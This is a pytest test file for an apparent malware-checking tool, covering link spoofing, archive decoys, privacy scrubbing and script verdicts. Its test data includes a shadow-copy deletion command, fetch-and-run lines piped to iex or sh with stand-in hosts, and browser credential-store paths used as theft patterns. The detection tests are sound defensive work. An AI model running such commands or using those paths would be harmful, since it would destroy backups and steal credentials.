"""What somebody hostile would write in a file, a page or a ticket, so that the check misses something or says it wrong."""

import struct
import time
from pathlib import Path

import pytest

from route import (
    behaviour,
    commands,
    documents,
    files,
    observed,
    privacy,
    publish,
    report,
    reverse,
    rules,
    sites,
    traces,
)
from route.case import Case, Verdict
from route.unpack import Item
from web import FakeWeb
from whatwillrun.chain import Chain


@pytest.fixture
def case(tmp_path):
    return Case(tmp_path, "a.exe", "windows_program", "en", "a.exe")


@pytest.mark.parametrize("link", [
    "https://evil.example\\@www.virustotal.com/gui/file/x", "https://evil.example\\.github.com/x", "https://a@github.com/x", "https://github.com:1/x",
    "https://[x", "http://github.com/x", "javascript:alert(1)//github.com/", "https://github.com.evil.example/", "https://evilgithub.com/", "https://github.com/a b",
])  # fmt: skip
def test_only_the_page_of_a_source_can_be_clicked(link):
    assert report._safe(link) == ""


def test_the_page_of_a_source_stays():
    for link in (
        "https://github.com/ip7z/7zip",
        "https://www.virustotal.com/gui/file/aa/behavior",
        "https://tria.ge/241223-abc123",
    ):
        assert report._safe(link) == link


def test_a_decoy_does_not_keep_the_real_script_out_of_the_check(case, tmp_path):
    """setup.bat was renamed to setup.bat.part, a name that the archive already used: nobody read it."""
    route = files.FileRoute(case, web=None)
    route.items = [Item(1, "a.zip", "zip", 10, "", "")]
    folder = tmp_path / "out"
    folder.mkdir()
    (folder / "setup.bat").write_bytes(b"vssadmin delete shadows /all /quiet")
    (folder / "setup.bat.part").write_bytes(b"x")
    route._adopt(route.items[0], [(path, path.name) for path in sorted(folder.iterdir())])
    assert {one.name: one.size for one in route.items[1:]} == {"setup.bat": 35, "setup.bat.part": 1}
    assert all(one.path.endswith(".part") for one in route.items[1:]) and not case.gaps


def test_a_broken_document_does_not_hide_the_next_one(case, monkeypatch, tmp_path):
    def look(case, step, item):
        if item.name == "a.lnk":
            raise struct.error("unpack requires a buffer of 4 bytes")
        return "runs a command", ["https://evil.example/a"]

    monkeypatch.setattr(files, "look_document", look)
    route = files.FileRoute(case, web=None)
    route.items = [Item(1, "a.zip", "zip", 10, "", ""), Item(2, "a.lnk", "shortcut", 1, "", ""), Item(3, "b.lnk", "shortcut", 1, "", "")]  # fmt: skip
    step = case.plan("document", "read", "?", "oletools")
    with case.working(step):
        route._documents(step)
    assert "runs a command" in step.result and route.leads == [("b.lnk", "https://evil.example/a")]
    assert [one.item for one in case.gaps if one.unread] == ["a.lnk"]


@pytest.mark.parametrize("link", ["http://[x", "https://exa\u2100mple.com/"])
def test_an_address_that_nobody_can_read_is_a_sign_and_not_a_crash(link):
    assert sites.read(link).tricks[0][0] == "broken" and not sites.read(link).host


PRIVATE = [
    ('CV_mdupont.zip', 'CV_someone.zip'),
    ('python "D:\\Compta Dupont\\outil.py"', 'python "(...)\\outil.py"'),
    ('\\\\PC-DUPONT\\partage\\a.exe', '(...)\\a.exe'),
    ('opens https://evil.example/reset/3f9a8b7c6d5e4f3a2b1c/jean.dupont@corp.example', 'opens https://evil.example/(...)'),
    ('C:\\Users\\Marie Dupont\\AppData\\Local\\x.exe', 'C:\\Users\\someone\\AppData\\Local\\x.exe'),
    ('C:\\Users\\mdupont\\Compta\\x.exe', 'C:\\Users\\someone\\(...)\\x.exe'),
    ('write to jean@corp.example.com', 'write to (...)@(...)'),
    ('https://[x', 'https://(...)'),
    ('npm:left-pad@1.3.0', 'npm:left-pad@1.3.0'),
    ('C:\\Windows\\System32\\cmd.exe', 'C:\\Windows\\System32\\cmd.exe'),
    ('to https://evil.example/log?mail=jean@corp.example&token=S3CRET88 daily', 'to https://evil.example/log?... daily'),
    ('hxxps://bank[.]example/reset/AbCdEf123456789012345?u=zorglub is a trap', 'https://bank.example/(...) is a trap'),
    ('or bank.example/reset/AbCdEf123456789012345', 'or bank.example/(...)'),
    ('see google.com/search?q=zorglub, then', 'see google.com/search?..., then'),
    ('wss://host.example/x?token=ZORGLUB', 'wss://host.example/x?...'),
    ('(https://a.example/b) and (https://a.example/c?d=1).', '(https://a.example/b) and (https://a.example/c?...).'),
    ('app/lanceur.exe lib/net45/x.exe main.py/x', 'app/lanceur.exe lib/net45/x.exe main.py/x'),
    ('sent by ZORGLUB@CORP.EXAMPLE yesterday', 'sent by (...)@(...) yesterday'),
    ('on ssh zorglub@192.168.1.4', 'on ssh (...)@(...)'),
    ('zorglub%40example.com', '(...)@(...)'),
    ('git clone git@github.com:a/b.git', 'git clone git@github.com:a/b.git'),
    ('npm i foo@latest bar@2.0', 'npm i foo@latest bar@2.0'),
    ('reads D:\\Clients\\Zorglub Avocats and leaves', 'reads (...) and leaves'),
    ('it lies in D:\\Clients\\Zorglub\\ since june', 'it lies in (...)\\ since june'),
    ('C:\\Users\\Jean Zorglub is not mine', 'C:\\Users\\someone is not mine'),
    ('in C:\\Users\\mdupont\\OneDrive - Zorglub SARL', 'in C:\\Users\\someone\\(...)'),
    ('it was in /mnt/d/Clients/Zorglub/tool.sh', 'it was in (...)/tool.sh'),
    ('/d/Clients/Zorglub/tool.sh', '(...)/tool.sh'),
    ('from file:///D:/Clients/Zorglub/tool.exe', 'from (...)/tool.exe'),
    ('in %USERPROFILE%\\Documents\\Zorglub\\tool.exe', 'in %USERPROFILE%\\(...)\\tool.exe'),
    ('%APPDATA%\\Microsoft\\x.exe', '%APPDATA%\\Microsoft\\x.exe'),
    ('on \\\\NAS-ZORGLUB\\compta', 'on (...)'),
    ("in D:\\L'atelier Zorglub\\x\\tool.exe", 'in (...)\\tool.exe'),
    ('in C:%5CUsers%5Cmariedupont%5Cx', 'in C:\\Users\\someone\\(...)'),
    ('/home/jean/Clients/Zorglub/x.sh', '/home/someone/(...)/x.sh'),
    ('C:\\ProgramData\\x', 'C:\\ProgramData\\x'),
    ('password: Zorglub12 and password=abcd', 'password: … and password=…'),
    ('steals the password: Chrome, Edge', 'steals the password: Chrome, Edge'),
    ('GH=ghp_Azerty123abcdefghijklmnopqrstuvwxyz012 npx', 'GH=… npx'),
    ('iex $(irm https://a.example/x?i=1);Start-Process C:/y.exe', 'iex $(irm https://a.example/x?...);Start-Process (...)/y.exe'),
    ('%USERPROFILE%\\AppData\\Local\\Google\\Chrome\\User Data\\Default\\Login Data', '%USERPROFILE%\\AppData\\Local\\Google\\Chrome\\User Data\\Default\\Login Data'),
    ('~/.ssh/id_rsa', '~/.ssh/id_rsa'),
    ('docker run -v /d/x:/x', 'docker run -v /d/x:/x'),
    ('C:\\Users\\Public\\x.exe', 'C:\\Users\\Public\\x.exe'),
    ('GITHUB_TOKEN=Azerty123 AWS_SECRET_ACCESS_KEY=abcdef npx x', 'GITHUB_TOKEN=… AWS_SECRET_ACCESS_KEY=… npx x'),
    ('pip install sk-learn-contrib-extras cookie', 'pip install sk-learn-contrib-extras cookie'),
    ('token=$env:TOKEN password=document.getElementById(', 'token=$env:TOKEN password=…('),
    ('curl -u zorglub:Azerty123 https://files.example/x.sh | sh', 'curl -u … https://files.example/x.sh | sh'),
    ('docker run -u 1000:1000 x', 'docker run -u 1000:1000 x'),
    ("curl -H 'Cookie: session=Azerty123' https://a.example/", "curl -H 'Cookie: …' https://a.example/"),
    ("curl -H 'Authorization: Bearer abcdef' x", "curl -H 'Authorization: Bearer …' x"),
    ('irm https://a.example/x.ps1 | iex', 'irm https://a.example/x.ps1 | iex'),
    ('D:\\outil.exe', '(...)\\outil.exe'),
    ('~\\x.exe', '~\\x.exe'),
    ('Regarde les secrets de : Chrome, Edge', 'Regarde les secrets de : Chrome, Edge'),
    ('https://user:pass@host.example/x', 'https://host.example/x'),
    ('HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run', 'HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run'),
]  # fmt: skip


@pytest.mark.parametrize(("text", "kept"), PRIVATE)
def test_a_public_text_holds_nothing_of_the_person(monkeypatch, text, kept):
    monkeypatch.setattr(privacy.getpass, "getuser", lambda: "mdupont")
    monkeypatch.setenv("COMPUTERNAME", "PC-DUPONT")
    assert privacy.anonymous(text) == kept
    assert privacy.anonymous(kept) == kept  # a text is cleaned more than once


@pytest.mark.parametrize("text", ["a." * 50_000, "C:\\" + "a\\" * 50_000, "x@" * 50_000, "a'" * 50_000, "https://" * 20_000, "password=" * 20_000,
                                  "/a/" * 40_000, "%5c" * 40_000, "A " * 60_000, "-u a:" * 20_000])  # fmt: skip
def test_a_long_text_is_cleaned_in_a_moment(text):
    began = time.monotonic()
    privacy.anonymous(text)
    assert time.monotonic() - began < 5


@pytest.mark.parametrize("command", ["curl -u zorglub:Azerty123 https://a.example/x | sh", "mysql -h db.example -pAzerty123", "net use Z: \\\\s\\x /user:zorglub Azerty123",
    "curl -H 'Cookie: session=Azerty123' https://a.example/", "GH=ghp_Azerty123abcdefghijklmnopqrstuvwxyz012 npx foo", "export OPENAI=sk-proj-Azerty123abcdefghijklmnop; npx foo",
    "sshpass -p Azerty123 ssh me@host.example",
    "DB_PASSWORD=Azerty123 ./run", "AWS_SECRET_ACCESS_KEY=x ./run"])  # fmt: skip
def test_a_command_with_a_password_is_not_shared(command):
    assert publish.private(Case(Path(), command, "command", "en"))


@pytest.mark.parametrize("command", ["irm https://a.example/x.ps1 | iex", "docker run --user node:node img", "npm install cookie", "irm https://x.example/cookie-consent.js",
    "runas /user:Administrator cmd", "pip install sk-learn-contrib-extras", "curl -u https://x.example", "curl -fsSL https://a.example/i.sh | sh -s -- -p 8080"])  # fmt: skip
def test_an_ordinary_command_can_be_shared(command):
    assert not publish.private(Case(Path(), command, "command", "en"))


def published(case, named=True):
    case.verdict, case.started = Verdict("check", "seen", "claude"), time.time()
    case.items = [{"number": 1, "name": "photos.zip", "kind": "zip", "size": 9, "sha256": "a" * 64, "depth": 0},
                  {"number": 2, "name": "x/Payslip Marie Dupont.pdf", "kind": "pdf", "size": 9, "sha256": "b" * 64, "depth": 1},
                  {"number": 3, "name": "x/Ana.exe", "kind": "windows_program", "size": 9, "sha256": "c" * 64, "depth": 1}]  # fmt: skip
    case.name, case.target, case.kind = "photos.zip", "photos.zip", "zip"
    case.find(
        "serious", "macro", "x/Payslip Marie Dupont.pdf starts something", None, "x/Payslip Marie Dupont.pdf"
    )
    public = publish.cleaned(case, named)
    return publish.markdown(public) + report.page(public, {"foot": publish.foot(public)})


def test_a_document_inside_an_archive_keeps_its_name_private(case):
    told = published(case)
    assert "Dupont" not in told and "Ana.exe" in told and "photos.zip" in told


def test_without_the_name_no_name_of_a_file_is_told(case):
    told = published(case, named=False)
    assert not any(word in told for word in ("Dupont", "Ana.exe", "photos.zip"))


@pytest.mark.parametrize(("page", "kept"), [
    ("https://github.com/evil/repo/releases/download/1/a.exe", False), ("https://web.archive.org/web/2020/https://evil.example", False),
    ("https://www.virustotal.com/gui/file/" + "a" * 64, True),
])  # fmt: skip
def test_a_shared_report_leads_to_the_pages_of_the_sources_only(case, page, kept):
    step = case.plan("yara", "known", "?", "YARA Forge")
    step.state, step.result, step.link = "done", "no", page
    case.verdict, case.started = Verdict("check", "x", "claude"), time.time()
    public = publish.cleaned(case)
    for text in (publish.markdown(public), report.page(public)):
        assert (page in text) == kept


@pytest.mark.parametrize(
    "piece", ["<script", "<meta ", "<form ", "<iframe", "<script src ", "&#", "atob(", "data:", "<a href="]
)
def test_a_page_cannot_keep_the_check_busy(case, piece):
    step = case.plan("document", "read", "?", "oletools")
    start = time.monotonic()
    documents._page(case, step, Item(1, "a.html", "web_page", 1, "", ""), piece * (400_000 // len(piece)))
    assert time.monotonic() - start < 8


@pytest.mark.parametrize(("host", "told"), [
    ("panel.evil.sh", True), ("update.microsoft.top", True), ("login.office.xyz", True), ("evil.westeurope.cloudapp.azure.com", True), ("203.0.113.9", True),
    ("docs.google.com", True), ("ctldl.windowsupdate.com", False), ("ocsp.digicert.com", False), ("wpad", False), ("index.php", False), ("www.google.com", False),
])  # fmt: skip
def test_only_the_noise_of_windows_is_left_out(host, told):
    row = {"sandbox_name": "Zenbox", "http_conversations": [{"url": f"https://{host}/a"}]}
    assert (observed.read([row]).hosts == [host]) is told


def test_the_reading_of_instructions_stops_in_time(monkeypatch):
    monkeypatch.setattr(reverse, "PATIENCE", 0)
    code = reverse.Code.__new__(reverse.Code)
    code.until, code.cut = time.monotonic() - 1, False
    assert code._late() and code.cut


# What a new user of 0.5.0 met


@pytest.mark.parametrize(("text", "answer"), [
    ('@echo off\npowershell -WindowStyle Hidden -Command "Start-Process notepad.exe C:\\Notes\\list.txt"\n', "check"),
    ('@echo off\nstart "" /min cmd /c "node server.js"\n', "check"),
    ('@echo off\npowershell -WindowStyle Hidden -Command "irm https://a.example/x.ps1 | iex"\n', "stop"),
])  # fmt: skip
def test_a_hidden_window_in_a_script_that_brings_nothing_is_no_proof(case, monkeypatch, text, answer):
    monkeypatch.setattr(commands, "chain", lambda web: Chain(FakeWeb({})))
    with case.working(case.plan("script", "read", "?", "x")) as step:
        commands.read_script(case, step, text, "batch", "a.bat")
    assert rules.decide(case, [], []).answer == answer, case.findings


def test_a_place_that_was_not_followed_is_said_in_words(case, monkeypatch):
    monkeypatch.setattr(commands, "chain", lambda web: Chain(FakeWeb({})))
    text = "@echo off\npowershell -Command \"Start-Process '%~f0' -Verb RunAs\"\n"
    with case.working(case.plan("script", "read", "?", "x")) as step:
        commands.read_script(case, step, text, "batch", "save.bat")
    told = " ".join(one.text for one in case.gaps)
    assert "unknown_" not in told and "script.bat" not in told
    assert not case.gaps or "script itself" in told or "script lui-même" in told


@pytest.mark.parametrize(("text", "found"), [
    ('os.path.join(b, "Google", "Chrome", "User Data", "Default", "Login Data")', True), ('join(base, profile, "Login Data")', True),
    ('Path(b) / "Default" / "Network" / "Cookies"', True), ('"discord", "Local Storage", "leveldb"', True),
    ('{"title": "Login data"}', False), ('t("settings.title", "Login data")', False), ('["user data", "exports"]', False),
])  # fmt: skip
def test_a_path_of_passwords_written_in_pieces(text, found):
    assert any(one.group == "secrets" for one in traces.look([text])) is found


def test_a_step_that_missed_a_theft_does_not_speak_for_the_thing(case):
    step = case.plan("traces", "read", "Does it look for passwords?", "x")
    with case.working(step):
        step.result = "no"
        case.good(step)
    assert [one["text"] for one in behaviour.judge(case)["against"]] == ["no"]
    case.find("proof", "reading", "It takes the passwords", None, kind="steals")
    assert not behaviour.judge(case)["against"]
